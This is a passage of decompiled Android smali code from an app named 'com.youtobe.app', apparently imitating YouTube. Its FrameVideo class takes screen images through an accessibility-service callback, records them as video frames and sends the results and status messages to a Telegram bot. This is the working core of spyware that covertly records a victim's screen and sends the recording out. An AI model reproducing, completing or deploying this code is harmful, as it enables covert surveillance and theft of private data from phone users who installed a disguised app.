    const-string v0, "\u274c Frame record fail: "

    const-string v1, "FrameVideo FAIL: "

    const-string v2, "FrameVideo start "

    const/4 v3, 0x0

    .line 70
    :try_start_7
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget v2, p0, Lcom/youtobe/app/FrameVideo;->seconds:I

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v2, "s"

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 71
    invoke-direct {p0}, Lcom/youtobe/app/FrameVideo;->prepare()V

    .line 72
    invoke-direct {p0}, Lcom/youtobe/app/FrameVideo;->loop()V
    :try_end_23
    .catch Ljava/lang/Exception; {:try_start_7 .. :try_end_23} :catch_3d
    .catchall {:try_start_7 .. :try_end_23} :catchall_3b

    .line 78
    invoke-direct {p0}, Lcom/youtobe/app/FrameVideo;->release()V

    .line 79
    sput-object v3, Lcom/youtobe/app/FrameVideo;->running:Lcom/youtobe/app/FrameVideo;

    .line 82
    iget v0, p0, Lcom/youtobe/app/FrameVideo;->frames:I

    if-gtz v0, :cond_37

    .line 83
    new-instance p0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v0, "\u274c Kono frame pai nai \u2014 accessibility ON ache to?"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 86
    :cond_37
    invoke-direct {p0}, Lcom/youtobe/app/FrameVideo;->send()V

    return-void

    :catchall_3b
    move-exception v0

    goto :goto_6b

    :catch_3d
    move-exception v2

    .line 75
    :try_start_3e
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 76
    new-instance v1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_65
    .catchall {:try_start_3e .. :try_end_65} :catchall_3b

    .line 78
    invoke-direct {p0}, Lcom/youtobe/app/FrameVideo;->release()V

    .line 79
    sput-object v3, Lcom/youtobe/app/FrameVideo;->running:Lcom/youtobe/app/FrameVideo;

    return-void

    .line 78
    :goto_6b
    invoke-direct {p0}, Lcom/youtobe/app/FrameVideo;->release()V

    .line 79
    sput-object v3, Lcom/youtobe/app/FrameVideo;->running:Lcom/youtobe/app/FrameVideo;

    .line 80
    throw v0
.end method

###### Class com.youtobe.app.FrameVideo.AnonymousClass0 (com.youtobe.app.FrameVideo$0)
.class public final synthetic Lcom/youtobe/app/FrameVideo$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Lcom/youtobe/app/MyAccessibilityService$BmpCb;


# instance fields
.field public final synthetic f$0:[Landroid/graphics/Bitmap;

.field public final synthetic f$1:Ljava/util/concurrent/CountDownLatch;


# direct methods
.method public synthetic constructor <init>([Landroid/graphics/Bitmap;Ljava/util/concurrent/CountDownLatch;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/FrameVideo$0;->f$0:[Landroid/graphics/Bitmap;

    iput-object p2, p0, Lcom/youtobe/app/FrameVideo$0;->f$1:Ljava/util/concurrent/CountDownLatch;

    return-void
.end method


# virtual methods
.method public final done(Landroid/graphics/Bitmap;Ljava/lang/String;)V
    .registers 4

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/FrameVideo$0;->f$0:[Landroid/graphics/Bitmap;

    iget-object p0, p0, Lcom/youtobe/app/FrameVideo$0;->f$1:Ljava/util/concurrent/CountDownLatch;

    invoke-static {v0, p0, p1, p2}, Lcom/youtobe/app/FrameVideo;->lambda$grab$0([Landroid/graphics/Bitmap;Ljava/util/concurrent/CountDownLatch;Landroid/graphics/Bitmap;Ljava/lang/String;)V

    return-void
.end method
